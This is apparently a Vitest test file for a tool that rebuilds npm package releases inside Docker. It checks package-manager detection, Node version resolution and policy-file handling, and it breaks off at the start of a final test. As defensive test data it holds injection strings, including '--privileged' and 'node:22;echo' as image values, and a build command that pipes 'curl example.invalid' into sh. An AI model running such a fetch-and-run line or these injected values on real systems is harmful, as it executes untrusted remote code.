import { describe, expect, it } from "vitest";
import { ToolError } from "../errors.js";
import type { PackageInfo, ProjectFiles, RepoInspection } from "./inspect.js";
import {
  OUT_DIR,
  parseNodeMajor,
  parseNodeMajorOption,
  parsePackDirOption,
  parseSourcePackageOption,
  planBuild,
  REPO_DIR,
} from "./plan.js";

const commit = "7d2900eca1c22b3f87c13987c8d4b7c9a29b733a";

function inspection(overrides: Partial<RepoInspection> = {}): RepoInspection {
  return {
    commit,
    lockfiles: [],
    lockfileDetails: {},
    nodeVersionFiles: {},
    hasYarnrcYml: false,
    hasPnpmWorkspace: false,
    hasLernaJson: false,
    hasSubmodules: false,
    packages: [],
    workflow: null,
    ...overrides,
  };
}

const single: PackageInfo = {
  dir: ".",
  name: "tiny",
  version: "1.0.0",
  scripts: { build: "tsc" },
};

function plan(insp: RepoInspection, target = { name: "tiny", version: "1.0.0" }, overrides = {}) {
  const result = planBuild({ inspection: insp, target, overrides });
  if (!result.ok) {
    throw new Error(result.reason);
  }
  return result.plan;
}

describe("planBuild: image override", () => {
  it.each([
    "node",
    "node:22-bookworm",
    "team/node:Tag_22",
    `node:${"x".repeat(128)}`,
    "registry.example.com:5000/team/node:22",
    "localhost:5000/team/nested/node:22",
    "ghcr.io/team/node",
    "team/node-alpine_22.1",
    `node@sha256:${"ab".repeat(32)}`,
    `node:22@sha256:${"ab".repeat(32)}`,
    `registry.example.com:5000/team/node:22@sha256:${"ab".repeat(32)}`,
  ])("keeps the valid image reference %j", (image) => {
    expect(plan(inspection({ packages: [single] }), undefined, { image }).image).toBe(image);
  });

  it.each([
    "",
    "--privileged",
    "-v",
    ":22",
    "node:",
    `node:${"x".repeat(129)}`,
    "node:22@sha256:",
    "registry.example.com:5000/",
    "node:22 --privileged",
    " node:22",
    "node:22 ",
    "node:22\n",
    "node:22\r",
    "node:22\t",
    "node\0",
    "node\x7f",
    "team//node",
    "node:22;echo",
    "node@",
    `node@sha256:${"a".repeat(63)}`,
    `node@sha256:${"a".repeat(65)}`,
    `node@sha256:${"g".repeat(64)}`,
  ])("rejects malformed image reference %j as a tool error", (image) => {
    expect(() => plan(inspection({ packages: [single] }), undefined, { image })).toThrow(
      new ToolError(
        `--image must be a Docker image reference such as node:22-bookworm, got ${JSON.stringify(image)}`,
      ),
    );
  });
});

describe("parseNodeMajorOption", () => {
  it.each([
    [undefined, undefined],
    ["22", 22],
    ["24", 24],
    ["10", 10],
    ["40", 40],
    [" 22 ", 22],
  ])("parses %j to %j", (input, expected) => {
    expect(parseNodeMajorOption(input)).toBe(expected);
  });

  it.each(["0x16", "0b10110", "1e1", "2e1", "22.0", "+22", "-22", "9", "41", "", "   ", "twenty"])(
    'rejects %j for --node and Input "node"',
    (input) => {
      expect(() => parseNodeMajorOption(input)).toThrow(
        new ToolError(
          `--node must be a Node.js major version such as 22, got ${JSON.stringify(input)}`,
        ),
      );
      if (input.trim() !== "") {
        expect(() => parseNodeMajorOption(input, 'Input "node"')).toThrow(
          new ToolError(
            `Input "node" must be a Node.js major version such as 22, got ${JSON.stringify(input)}`,
          ),
        );
      }
    },
  );
});

describe("planBuild: package selection", () => {
  it("fails when the package is not in the repository", () => {
    expect(
      planBuild({
        inspection: inspection({ packages: [single] }),
        target: { name: "other", version: "1.0.0" },
      }),
    ).toEqual({
      ok: false,
      reason: "package other was not found in the repository at this commit",
    });
  });

  it("prefers the directory whose version matches, and fails on ambiguity", () => {
    const packages: PackageInfo[] = [
      { dir: "packages/a", name: "dup", version: "1.0.0" },
      { dir: "packages/b", name: "dup", version: "2.0.0" },
    ];
    expect(plan(inspection({ packages }), { name: "dup", version: "2.0.0" }).packageDir).toBe(
      "packages/b",
    );
    expect(
      planBuild({
        inspection: inspection({ packages }),
        target: { name: "dup", version: "3.0.0" },
      }),
    ).toMatchObject({
      ok: false,
      reason: expect.stringContaining("several package.json files are named dup"),
    });
  });

  it("refuses private packages and warns on a version mismatch", () => {
    expect(
      planBuild({
        inspection: inspection({ packages: [{ ...single, private: true }] }),
        target: { name: "tiny", version: "1.0.0" },
      }),
    ).toEqual({
      ok: false,
      reason: "tiny at . is marked private",
    });
    const result = plan(inspection({ packages: [single] }), { name: "tiny", version: "1.0.1" });
    expect(result.warnings).toContain(
      "repository has version 1.0.0 at this commit, the release is 1.0.1",
    );
  });
});

describe("planBuild: package manager and commands", () => {
  it("npm with a lockfile: ci, rebuild, build, pack", () => {
    const result = plan(
      inspection({
        packages: [single],
        lockfiles: ["package-lock.json"],
        lockfileDetails: { npm: 3 },
      }),
    );
    expect(result.manager).toEqual({ name: "npm", spec: undefined, source: "package-lock.json" });
    expect(result.install).toEqual({ argv: ["npm", "ci", "--ignore-scripts"], cwd: REPO_DIR });
    expect(result.rebuildDeps).toEqual({ argv: ["npm", "rebuild"], cwd: REPO_DIR });
    expect(result.build).toEqual({ argv: ["npm", "run", "build"], cwd: REPO_DIR });
    expect(result.pack).toEqual({
      argv: ["npm", "pack", "--pack-destination", OUT_DIR],
      cwd: REPO_DIR,
    });
    expect(result.warnings).toEqual([]);
  });

  it("npm without any lockfile installs with a warning", () => {
    const result = plan(inspection({ packages: [single] }));
    expect(result.install?.argv).toEqual(["npm", "install", "--ignore-scripts"]);
    expect(result.warnings).toEqual([
      "no lockfile found: dependency versions are not pinned, so the rebuild may drift",
    ]);
  });

  it("pnpm monorepo via packageManager: filtered build, pack in the package dir", () => {
    const root: PackageInfo = {
      dir: ".",
      name: "monorepo",
      private: true,
      packageManager: "pnpm@10.4.1+sha512.abc",
      scripts: { build: "turbo build" },
    };
    const pkg: PackageInfo = {
      dir: "packages/core",
      name: "@scope/core",
      version: "2.0.0",
      scripts: { build: "tsup" },
    };
    const result = plan(
      inspection({
        packages: [root, pkg],
        lockfiles: ["pnpm-lock.yaml"],
        lockfileDetails: { pnpm: "9.0" },
        hasPnpmWorkspace: true,
      }),
      { name: "@scope/core", version: "2.0.0" },
    );
    expect(result.manager).toEqual({
      name: "pnpm",
      spec: "pnpm@10.4.1",
      source: "packageManager field",
    });
    expect(result.install).toEqual({
      argv: ["corepack", "pnpm@10.4.1", "install", "--frozen-lockfile", "--ignore-scripts"],
      cwd: REPO_DIR,
    });
    expect(result.rebuildDeps).toEqual({
      argv: ["corepack", "pnpm@10.4.1", "-r", "rebuild"],
      cwd: REPO_DIR,
    });
    expect(result.build).toEqual({
      argv: ["corepack", "pnpm@10.4.1", "--filter", "@scope/core...", "run", "build"],
      cwd: REPO_DIR,
    });
    expect(result.pack).toEqual({
      argv: ["corepack", "pnpm@10.4.1", "pack", "--pack-destination", OUT_DIR],
      cwd: `${REPO_DIR}/packages/core`,
    });
  });

  it("pnpm from the lockfile version when there is no packageManager field", () => {
    expect(
      plan(
        inspection({
          packages: [single],
          lockfiles: ["pnpm-lock.yaml"],
          lockfileDetails: { pnpm: "6.0" },
        }),
      ).manager,
    ).toEqual({
      name: "pnpm",
      spec: "pnpm@8",
      source: "pnpm-lock.yaml (lockfileVersion 6.0)",
    });
  });

  it("Yarn Berry monorepo: immutable install without builds, recursive workspace build", () => {
    const root: PackageInfo = {
      dir: ".",
      name: "root",
      private: true,
      hasWorkspaces: true,
      packageManager: "yarn@4.6.0",
    };
    const pkg: PackageInfo = {
      dir: "packages/x",
      name: "x",
      version: "1.0.0",
      scripts: { build: "tsc" },
    };
    const result = plan(
      inspection({
        packages: [root, pkg],
        lockfiles: ["yarn.lock"],
        lockfileDetails: { yarnBerry: true },
        hasYarnrcYml: true,
      }),
      { name: "x", version: "1.0.0" },
    );
    expect(result.manager.name).toBe("yarn-berry");
    expect(result.install?.argv).toEqual([
      "corepack",
      "yarn@4.6.0",
      "install",
      "--immutable",
      "--mode=skip-build",
    ]);
    expect(result.rebuildDeps?.argv).toEqual(["corepack", "yarn@4.6.0", "rebuild"]);
    expect(result.build?.argv).toEqual([
      "corepack",
      "yarn@4.6.0",
      "workspaces",
      "foreach",
      "-Rt",
      "--from",
      "x",
      "run",
      "build",
    ]);
    expect(result.pack).toEqual({
      argv: ["corepack", "yarn@4.6.0", "pack", "--out", `${OUT_DIR}/package.tgz`],
      cwd: `${REPO_DIR}/packages/x`,
    });
  });

  it("Yarn classic: frozen lockfile, no rebuild step", () => {
    const result = plan(
      inspection({
        packages: [single],
        lockfiles: ["yarn.lock"],
        lockfileDetails: { yarnBerry: false },
      }),
    );
    expect(result.manager).toEqual({
      name: "yarn-classic",
      spec: "yarn@1",
      source: "yarn.lock (classic format)",
    });
    expect(result.install?.argv).toEqual([
      "corepack",
      "yarn@1",
      "install",
      "--frozen-lockfile",
      "--ignore-scripts",
    ]);
    expect(result.rebuildDeps).toBeUndefined();
    expect(result.pack.argv).toEqual([
      "corepack",
      "yarn@1",
      "pack",
      "--filename",
      `${OUT_DIR}/package.tgz`,
    ]);
  });

  it("npm workspaces: root build script runs from the root", () => {
    const root: PackageInfo = {
      dir: ".",
      name: "root",
      private: true,
      hasWorkspaces: true,
      scripts: { build: "npm run build --workspaces" },
    };
    const pkg: PackageInfo = {
      dir: "packages/x",
      name: "x",
      version: "1.0.0",
      scripts: { build: "tsc" },
    };
    const result = plan(inspection({ packages: [root, pkg], lockfiles: ["package-lock.json"] }), {
      name: "x",
      version: "1.0.0",
    });
    expect(result.build).toEqual({ argv: ["npm", "run", "build"], cwd: REPO_DIR });
    expect(result.buildSource).toBe('"build" script of packages/x (run from the root)');
  });

  it("falls back to the root build script, or to no build at all", () => {
    const root: PackageInfo = {
      dir: ".",
      name: "root",
      private: true,
      hasWorkspaces: true,
      scripts: { build: "make" },
    };
    const pkg: PackageInfo = { dir: "packages/x", name: "x", version: "1.0.0" };
    expect(
      plan(inspection({ packages: [root, pkg] }), { name: "x", version: "1.0.0" }),
    ).toMatchObject({
      build: { argv: ["npm", "run", "build"], cwd: REPO_DIR },
      buildSource: 'root "build" script',
    });
    expect(plan(inspection({ packages: [{ ...single, scripts: {} }] }))).toMatchObject({
      build: undefined,
      buildSource: "no build script; packing the checkout as is",
    });
  });

  it("honours --build-command and publishConfig.directory", () => {
    const pkg: PackageInfo = { ...single, publishConfig: { directory: "dist" } };
    const result = plan(inspection({ packages: [pkg] }), undefined, {
      buildCommand: "make release",
    });
    expect(result.build).toEqual({ argv: ["bash", "-c", "make release"], cwd: REPO_DIR });
    expect(result.packDir).toBe(`${REPO_DIR}/dist`);
    expect(result.pack.cwd).toBe(`${REPO_DIR}/dist`);
    expect(
      planBuild({
        inspection: inspection({ packages: [{ ...single, publishConfig: { directory: "../x" } }] }),
        target: { name: "tiny", version: "1.0.0" },
      }),
    ).toMatchObject({ ok: false });
  });

  it("rejects bun lockfiles for now", () => {
    expect(
      planBuild({
        inspection: inspection({ packages: [single], lockfiles: ["bun.lock"] }),
        target: { name: "tiny", version: "1.0.0" },
      }),
    ).toEqual({
      ok: false,
      reason: "bun lockfiles are not supported yet",
    });
  });
});

describe("planBuild: Node version", () => {
  it("prefers the release workflow's setup-node version", () => {
    const workflow =
      "steps:\n  - uses: actions/setup-node@v4\n    with:\n      node-version: '20.x'\n";
    const result = plan(
      inspection({ packages: [single], workflow, nodeVersionFiles: { ".nvmrc": "18" } }),
    );
    expect(result).toMatchObject({
      nodeMajor: 20,
      nodeSource: 'workflow node-version "20.x"',
      image: "node:20-bookworm",
    });
  });

  it("follows node-version-file to the file it names", () => {
    const workflow = "      node-version-file: .nvmrc\n";
    expect(
      plan(
        inspection({ packages: [single], workflow, nodeVersionFiles: { ".nvmrc": "v22.14.0\n" } }),
      ),
    ).toMatchObject({
      nodeMajor: 22,
      nodeSource: "workflow node-version-file .nvmrc",
    });
  });

  it("skips unresolvable matrix expressions and lts/* gets an explicit assumption", () => {
    const matrix = `node-version: \${{ matrix.node }}\n`;
    expect(
      plan(
        inspection({
          packages: [single],
          workflow: matrix,
          nodeVersionFiles: { ".node-version": "20" },
        }),
      ).nodeSource,
    ).toBe(".node-version");
    expect(
      plan(inspection({ packages: [single], workflow: "node-version: lts/*\n" })),
    ).toMatchObject({
      nodeMajor: 24,
      nodeSource: 'workflow node-version "lts/*" (assumed 24; use --node to override)',
    });
  });

  it("falls back to .nvmrc, .tool-versions, engines.node, then 22", () => {
    expect(
      plan(inspection({ packages: [single], nodeVersionFiles: { ".nvmrc": "lts/iron" } }))
        .nodeMajor,
    ).toBe(20);
    expect(
      plan(
        inspection({
          packages: [single],
          nodeVersionFiles: { ".tool-versions": "python 3.12\nnodejs 18.20.4\n" },
        }),
      ).nodeMajor,
    ).toBe(18);
    expect(
      plan(inspection({ packages: [{ ...single, engines: { node: "^20.0.0 || >=22" } }] })),
    ).toMatchObject({
      nodeMajor: 20,
      nodeSource: 'engines.node "^20.0.0 || >=22"',
    });
    expect(plan(inspection({ packages: [single] }))).toMatchObject({
      nodeMajor: 22,
      nodeSource: "default",
    });
  });

  it("handles aliases like lts/* and node in .nvmrc and .node-version", () => {
    expect(
      plan(inspection({ packages: [single], nodeVersionFiles: { ".nvmrc": "lts/*\n" } })),
    ).toMatchObject({
      nodeMajor: 24,
      nodeSource: '.nvmrc "lts/*" (assumed 24; use --node to override)',
    });
    expect(
      plan(inspection({ packages: [single], nodeVersionFiles: { ".node-version": "node\n" } })),
    ).toMatchObject({
      nodeMajor: 24,
      nodeSource: '.node-version "node" (assumed 24; use --node to override)',
    });
  });

  it("warns when .nvmrc or .node-version cannot be understood", () => {
    const result = plan(
      inspection({
        packages: [{ ...single, engines: { node: ">=20" } }],
        nodeVersionFiles: { ".nvmrc": "lts/argon\n" },
      }),
    );
    expect(result.nodeMajor).toBe(20);
    expect(result.warnings).toContain(
      '.nvmrc "lts/argon" not understood; using Node 20 (engines.node ">=20")',
    );
  });

  it("quotes only the first line of a multi-line unreadable .nvmrc", () => {
    const longFirstLine = "a".repeat(60);
    const result = plan(
      inspection({
        packages: [{ ...single, engines: { node: ">=20" } }],
        nodeVersionFiles: { ".nvmrc": `${longFirstLine}\ninjected second line\n` },
      }),
    );
    expect(result.nodeMajor).toBe(20);
    expect(result.warnings).toContain(
      `.nvmrc "${"a".repeat(40)}" not understood; using Node 20 (engines.node ">=20")`,
    );
    for (const warning of result.warnings) {
      expect(warning).not.toContain("\n");
      expect(warning).not.toContain("\r");
    }
  });

  it("lets --node and --image override everything", () => {
    expect(
      plan(inspection({ packages: [single], workflow: "node-version: 20\n" }), undefined, {
        nodeMajor: 24,
        image: "node:24-alpine",
      }),
    ).toMatchObject({
      nodeMajor: 24,
      nodeSource: "--node option",
      image: "node:24-alpine",
    });
  });
});

describe("parseNodeMajor", () => {
  it.each([
    ["22", 22],
    ["v22.14.0", 22],
    ["20.x", 20],
    ["lts/fermium", 14],
    ["lts/gallium", 16],
    ["lts/jod", 22],
    [">=18.17.0", 18],
    ["^20.0.0 || >=22", 20],
    ["18 || 20 || 22", 18],
    ["", undefined],
    ["latest", undefined],
  ])("parses %j as %s", (text, expected) => {
    expect(parseNodeMajor(text)).toBe(expected);
  });
});

describe("planBuild: skipping the install stage", () => {
  it("skips install for an npm package with no build step and no pack-time scripts", () => {
    const result = plan(
      inspection({
        packages: [{ ...single, scripts: { test: "tap" } }],
        lockfiles: ["package-lock.json"],
      }),
    );
    expect(result.install).toBeUndefined();
    expect(result.rebuildDeps).toBeUndefined();
    expect(result.installSkipped).toBe(
      "no build step and no pack-time scripts, so npm pack needs no node_modules",
    );
    expect(result.pack.argv).toEqual(["npm", "pack", "--pack-destination", OUT_DIR]);
  });

  it("keeps the install stage when a pack-time script, a build, publishConfig.directory or another manager is involved", () => {
    expect(
      plan(inspection({ packages: [{ ...single, scripts: { prepare: "husky" } }] })).install,
    ).toBeDefined();
    expect(plan(inspection({ packages: [single] })).install).toBeDefined();
    expect(
      plan(
        inspection({
          packages: [{ ...single, scripts: {}, publishConfig: { directory: "dist" } }],
        }),
      ).install,
    ).toBeDefined();
    expect(
      plan(inspection({ packages: [{ ...single, scripts: {} }], lockfiles: ["pnpm-lock.yaml"] }))
        .install,
    ).toBeDefined();
  });
});

describe("planBuild: pnpm root packages and released versions", () => {
  it("builds a root pnpm package with a plain run, since --filter never matches the workspace root", () => {
    const result = plan(
      inspection({
        packages: [{ ...single, packageManager: "pnpm@10.9.0" }],
        lockfiles: ["pnpm-lock.yaml"],
        lockfileDetails: { pnpm: "9.0" },
      }),
    );
    expect(result.build).toEqual({
      argv: ["corepack", "pnpm@10.9.0", "run", "build"],
      cwd: REPO_DIR,
    });
  });

  it("applies the released version before packing when the commit carries another one", () => {
    const placeholder = { ...single, version: "0.0.0-semantic-release" };
    expect(
      plan(inspection({ packages: [placeholder] }), { name: "tiny", version: "4.23.15" })
        .setVersion,
    ).toBe("4.23.15");
    expect(plan(inspection({ packages: [single] })).setVersion).toBeUndefined();
  });
});

describe("planBuild: Lerna repositories without npm workspaces", () => {
  const root: PackageInfo = {
    dir: ".",
    name: "root",
    private: true,
    scripts: { build: "lerna run tsc" },
  };
  const core: PackageInfo = {
    dir: "packages/core",
    name: "@actions/core",
    version: "3.0.1",
    scripts: { tsc: "tsc -p tsconfig.json" },
    lockfiles: ["package-lock.json"],
  };
  const lerna = inspection({
    packages: [root, core],
    lockfiles: ["package-lock.json"],
    hasLernaJson: true,
  });

  it("treats lerna.json as a workspace, installs the package itself, and runs the script the root lerna build names", () => {
    const result = plan(lerna, { name: "@actions/core", version: "3.0.1" });
    expect(result.install).toEqual({ argv: ["npm", "ci", "--ignore-scripts"], cwd: REPO_DIR });
    expect(result.installExtra).toEqual({
      argv: ["npm", "ci", "--ignore-scripts"],
      cwd: `${REPO_DIR}/packages/core`,
    });
    expect(result.build).toEqual({ argv: ["npm", "run", "tsc"], cwd: `${REPO_DIR}/packages/core` });
    expect(result.buildSource).toBe(
      '"tsc" script of packages/core (named by the root lerna build)',
    );
  });

  it("falls back to the root build when the package lacks the named script, and never adds a second install with npm workspaces", () => {
    const other = { ...core, scripts: {} };
    expect(
      plan(inspection({ ...lerna, packages: [root, other] }), {
        name: "@actions/core",
        version: "3.0.1",
      }),
    ).toMatchObject({
      build: { argv: ["npm", "run", "build"], cwd: REPO_DIR },
      buildSource: 'root "build" script',
    });
    const withWorkspaces = inspection({
      ...lerna,
      packages: [{ ...root, hasWorkspaces: true }, core],
    });
    expect(
      plan(withWorkspaces, { name: "@actions/core", version: "3.0.1" }).installExtra,
    ).toBeUndefined();
  });
});

describe("planBuild: package manager detection table", () => {
  it.each([
    ["npm@10.9.2", "npm", "npm@10.9.2", "packageManager field"],
    ["pnpm@9.15.0+sha512.x", "pnpm", "pnpm@9.15.0", "packageManager field"],
    ["yarn@1.22.22", "yarn-classic", "yarn@1.22.22", "packageManager field"],
    ["yarn@4.6.0", "yarn-berry", "yarn@4.6.0", "packageManager field"],
  ])("detects manager from packageManager field %s", (field, name, spec, source) => {
    const result = plan(inspection({ packages: [{ ...single, packageManager: field }] }));
    expect(result.manager).toEqual({ name, spec, source });
  });

  it.each([
    ["5.3", "pnpm@6"],
    ["5.4", "pnpm@7"],
    ["6.0", "pnpm@8"],
    ["9.0", "pnpm@10"],
  ])("detects pnpm from lockfileVersion %s", (version, spec) => {
    const result = plan(
      inspection({
        packages: [single],
        lockfiles: ["pnpm-lock.yaml"],
        lockfileDetails: { pnpm: version },
      }),
    );
    expect(result.manager).toEqual({
      name: "pnpm",
      spec,
      source: `pnpm-lock.yaml (lockfileVersion ${version})`,
    });
  });

  it("detects Berry yarn.lock", () => {
    const result = plan(
      inspection({
        packages: [single],
        lockfiles: ["yarn.lock"],
        lockfileDetails: { yarnBerry: true },
      }),
    );
    expect(result.manager).toEqual({
      name: "yarn-berry",
      spec: "yarn@4",
      source: "yarn.lock (Berry format)",
    });
  });

  it("detects classic yarn.lock", () => {
    const result = plan(
      inspection({
        packages: [single],
        lockfiles: ["yarn.lock"],
        lockfileDetails: { yarnBerry: false },
      }),
    );
    expect(result.manager).toEqual({
      name: "yarn-classic",
      spec: "yarn@1",
      source: "yarn.lock (classic format)",
    });
  });

  it("detects package-lock.json", () => {
    const result = plan(inspection({ packages: [single], lockfiles: ["package-lock.json"] }));
    expect(result.manager).toEqual({
      name: "npm",
      spec: undefined,
      source: "package-lock.json",
    });
  });

  it("falls back to npm with a warning when there is no lockfile", () => {
    const result = plan(inspection({ packages: [single] }));
    expect(result.manager).toEqual({
      name: "npm",
      spec: undefined,
      source: "default (no lockfile)",
    });
    expect(result.warnings).toContain(
      "no lockfile found: dependency versions are not pinned, so the rebuild may drift",
    );
  });
});

describe("planBuild: unknown package managers", () => {
  it("refuses a packageManager field it cannot run instead of guessing another tool", () => {
    const result = planBuild({
      inspection: inspection({
        packages: [{ ...single, packageManager: "nub@0.8.3" }],
        lockfiles: ["pnpm-lock.yaml"],
      }),
      target: { name: "tiny", version: "1.0.0" },
    });
    expect(result).toEqual({
      ok: false,
      reason: 'package manager "nub@0.8.3" is not supported (only npm, pnpm and yarn are)',
    });
  });

  it.each([
    ["npm@latest", "npm@10.9.2"],
    ["pnpm@^9", "pnpm@10.9.0"],
    ["yarn@latest", "yarn@4.6.0"],
  ])("requires an exact version for known manager %s", (field, example) => {
    const result = planBuild({
      inspection: inspection({
        packages: [{ ...single, packageManager: field }],
      }),
      target: { name: "tiny", version: "1.0.0" },
    });
    expect(result).toEqual({
      ok: false,
      reason: `package manager "${field}" must name an exact version such as ${example}`,
    });
  });

  it("supports mise node in .tool-versions and volta.node in package.json", () => {
    const misePlan = plan(
      inspection({ packages: [single], nodeVersionFiles: { ".tool-versions": "node 20.11.0\n" } }),
    );
    expect(misePlan.nodeMajor).toBe(20);
    expect(misePlan.nodeSource).toBe(".tool-versions");

    const voltaPlan = plan(
      inspection({
        packages: [
          {
            dir: ".",
            name: "tiny",
            version: "1.0.0",
            volta: { node: "22.14.0" },
            engines: { node: ">=18" },
          },
        ],
      }),
    );
    expect(voltaPlan.nodeMajor).toBe(22);
    expect(voltaPlan.nodeSource).toBe('volta.node "22.14.0"');
  });

  it("falls back to engines when volta is empty", () => {
    const fallbackPlan = plan(
      inspection({
        packages: [
          {
            dir: ".",
            name: "tiny",
            version: "1.0.0",
            volta: {},
            engines: { node: ">=20" },
          },
        ],
      }),
    );
    expect(fallbackPlan.nodeMajor).toBe(20);
    expect(fallbackPlan.nodeSource).toBe('engines.node ">=20"');
  });
});

describe("planBuild: the policy file of the source (#244)", () => {
  const text = (value: unknown) => JSON.stringify(value);
  const withRoot = (value: unknown, extra: Partial<RepoInspection> = {}) =>
    inspection({
      packages: [single],
      rootPolicy: { path: "releaseproof.json", text: text(value) },
      ...extra,
    });
  const planWith = (insp: RepoInspection, overrides = {}, usePolicy?: boolean) => {
    const result = planBuild({
      inspection: insp,
      target: { name: "tiny", version: "1.0.0" },
      overrides,
      usePolicy,
    });
    if (!result.ok) {
      throw new Error(result.reason);
    }
    return result.plan;
  };

  it("has no policy when the commit has no file", () => {
    expect(plan(inspection({ packages: [single] })).policy).toBeUndefined();
  });

  it("takes the build command and the Node.js version from the file", () => {
    const planned = planWith(withRoot({ build: { command: "pnpm run build:release", node: 20 } }));
    expect(planned.build).toEqual({
      argv: ["bash", "-c", "pnpm run build:release"],
      cwd: REPO_DIR,
    });
    expect(planned.buildSource).toBe("releaseproof.json in the source");
    expect(planned.nodeMajor).toBe(20);
    expect(planned.nodeSource).toBe("releaseproof.json in the source");
    expect(planned.image).toBe("node:20-bookworm");
    expect(planned.policy).toMatchObject({
      file: "releaseproof.json",
      applied: true,
      problems: [],
      used: ["build.node", "build.command"],
      overridden: [],
    });
  });

  it("lets --build-command and --node win, and says what they replaced", () => {
    const planned = planWith(withRoot({ build: { command: "make", node: 20 } }), {
      buildCommand: "npm run build",
      nodeMajor: 24,
    });
    expect(planned.build?.argv).toEqual(["bash", "-c", "npm run build"]);
    expect(planned.buildSource).toBe("--build-command option");
    expect(planned.nodeMajor).toBe(24);
    expect(planned.nodeSource).toBe("--node option");
    expect(planned.policy).toMatchObject({
      used: [],
      overridden: ["build.node", "build.command"],
    });
  });

  it("mixes: one setting from an option, the other from the file", () => {
    const planned = planWith(withRoot({ build: { command: "make", node: 20 } }), {
      nodeMajor: 24,
    });
    expect(planned.build?.argv).toEqual(["bash", "-c", "make"]);
    expect(planned.nodeMajor).toBe(24);
    expect(planned.policy).toMatchObject({ used: ["build.command"], overridden: ["build.node"] });
  });

  it("prefers the file to what the release workflow or .nvmrc say", () => {
    const planned = planWith(
      withRoot(
        { build: { node: 20 } },
        { nodeVersionFiles: { ".nvmrc": "18" }, workflow: "node-version: 24" },
      ),
    );
    expect(planned.nodeMajor).toBe(20);
    expect(planned.nodeSource).toBe("releaseproof.json in the source");
  });

  it("detects the build as usual for what the file does not set", () => {
    const planned = planWith(withRoot({ repository: "acme/widgets" }));
    expect(planned.buildSource).toBe('"build" script of the package');
    expect(planned.nodeMajor).toBe(22);
    expect(planned.policy).toMatchObject({
      applied: true,
      used: [],
      overridden: [],
      policy: { repository: "acme/widgets" },
    });
  });

  it("uses nothing from the file with usePolicy false, and still says it is there", () => {
    const planned = planWith(withRoot({ build: { command: "make", node: 20 } }), {}, false);
    expect(planned.buildSource).toBe('"build" script of the package');
    expect(planned.nodeMajor).toBe(22);
    expect(planned.policy).toEqual({
      file: "releaseproof.json",
      applied: false,
      text: text({ build: { command: "make", node: 20 } }),
      policy: { build: {}, acknowledge: [] },
      problems: [],
      used: [],
      overridden: [],
    });
  });

  it("uses the file next to the package, not the one at the root, and never merges them", () => {
    const nested: PackageInfo = {
      dir: "packages/tiny",
      name: "tiny",
      version: "1.0.0",
      scripts: { build: "tsc" },
      policy: { path: "packages/tiny/releaseproof.json", text: text({ build: { node: 20 } }) },
    };
    const planned = planWith(
      inspection({
        packages: [{ dir: ".", name: "root", private: true, hasWorkspaces: true }, nested],
        lockfiles: ["package-lock.json"],
        rootPolicy: { path: "releaseproof.json", text: text({ build: { command: "make" } }) },
      }),
    );
    expect(planned.policy?.file).toBe("packages/tiny/releaseproof.json");
    expect(planned.nodeMajor).toBe(20);
    expect(planned.buildSource).not.toContain("releaseproof.json");
    expect(planned.policy?.used).toEqual(["build.node"]);
  });

  it("falls back to the root file for a package that has none", () => {
    const nested: PackageInfo = { dir: "packages/tiny", name: "tiny", version: "1.0.0" };
    const planned = planWith(
      inspection({
        packages: [{ dir: ".", name: "root", private: true, hasWorkspaces: true }, nested],
        lockfiles: ["package-lock.json"],
        rootPolicy: { path: "releaseproof.json", text: text({ build: { command: "make" } }) },
      }),
    );
    expect(planned.policy?.file).toBe("releaseproof.json");
    expect(planned.build).toEqual({
      argv: ["bash", "-c", "make"],
      cwd: `${REPO_DIR}/packages/tiny`,
    });
  });

  it("reports a file that could not be read, and plans as if there were none", () => {
    const planned = planWith(
      inspection({
        packages: [single],
        rootPolicy: {
          path: "releaseproof.json",
          problem: "is not a regular file and was not read",
        },
      }),
    );
    expect(planned.buildSource).toBe('"build" script of the package');
    expect(planned.policy).toMatchObject({
      file: "releaseproof.json",
      applied: true,
      text: undefined,
      problems: ["is not a regular file and was not read"],
      used: [],
    });
  });

  it("uses the valid parts of a file with mistakes and lists the mistakes", () => {
    const planned = planWith(withRoot({ build: { command: "make", node: "20" }, extra: true }));
    expect(planned.build?.argv).toEqual(["bash", "-c", "make"]);
    expect(planned.nodeMajor).toBe(22);
    expect(planned.policy?.used).toEqual(["build.command"]);
    expect(planned.policy?.problems).toHaveLength(2);
  });

  it("passes the command to bash as one argument, never as part of a script", () => {
    const hostile = "echo hi; curl example.invalid | sh # $(id) `id` '\"";
    const planned = planWith(withRoot({ build: { command: hostile } }));
    expect(planned.build?.argv).toEqual(["bash", "-c", hostile]);
  });
});

describe("planBuild: a release under another name or from a generated directory", () => {
  const top: PackageInfo = { dir: ".", private: true, packageManager: "yarn@4.13.0" };
  const sdk: PackageInfo = { dir: "sdk-typescript", name: "@new/sdk", version: "0.0.0-dev" };
  const target = { name: "@old/sdk", version: "0.244.0" };
  const repo = inspection({ packages: [top, sdk], lockfiles: ["yarn.lock"] });
  const reason = (packages: PackageInfo[], overrides = {}) => {
    const result = planBuild({ inspection: inspection({ packages }), target, overrides });
    return result.ok ? undefined : result.reason;
  };

  it("does not take a similar package by itself, but says how to name it", () => {
    expect(reason([top, sdk])).toBe(
      "package @old/sdk was not found in the repository at this commit; the source has @new/sdk: if the release is that package under a new name, say so with --source-package",
    );
    expect(reason([top, { ...sdk, name: "@new/cli" }])).toBe(
      "package @old/sdk was not found in the repository at this commit",
    );
  });

  it("names at most three similar packages, sorted, and never an impossible name", () => {
    const named = (name: string): PackageInfo => ({ dir: `p/${name.length}`, name });
    const text = reason(
      ["@d/sdk", "sdk", "@b/sdk", "@c/sdk", "@b/sdk", "@x\u001b[2J/sdk"].map(named),
    );
    expect(text).toContain("the source has @b/sdk, @c/sdk, @d/sdk: if");
    expect(text).not.toContain("\u001b");
  });

  it("says when the package named with --source-package does not exist either", () => {
    expect(reason([top, sdk], { sourcePackage: "@new/other" })).toBe(
      "package @new/other was not found in the repository at this commit",
    );
  });

  it("builds the source package and gives the packed package.json the new name", () => {
    const result = plan(
      inspection({
        packages: [
          { dir: ".", private: true, packageManager: "pnpm@10.4.1" },
          { dir: "packages/sdk", name: "@new/sdk", version: "0.244.0", scripts: { build: "tsc" } },
        ],
        hasPnpmWorkspace: true,
      }),
      target,
      { sourcePackage: "@new/sdk" },
    );
    expect(result).toMatchObject({
      packageName: "@old/sdk",
      sourceName: "@new/sdk",
      packedManifest: { name: "@old/sdk" },
      packDir: `${REPO_DIR}/packages/sdk`,
    });
    expect(result.build?.argv).toContain("@new/sdk...");
    expect(result.setVersion).toBeUndefined();
    expect(result.warnings).toEqual([
      "the source names the package @new/sdk; it was rebuilt as @old/sdk because --source-package says so",
    ]);
  });

  it("uses the source name for a Yarn Berry workspace build", () => {
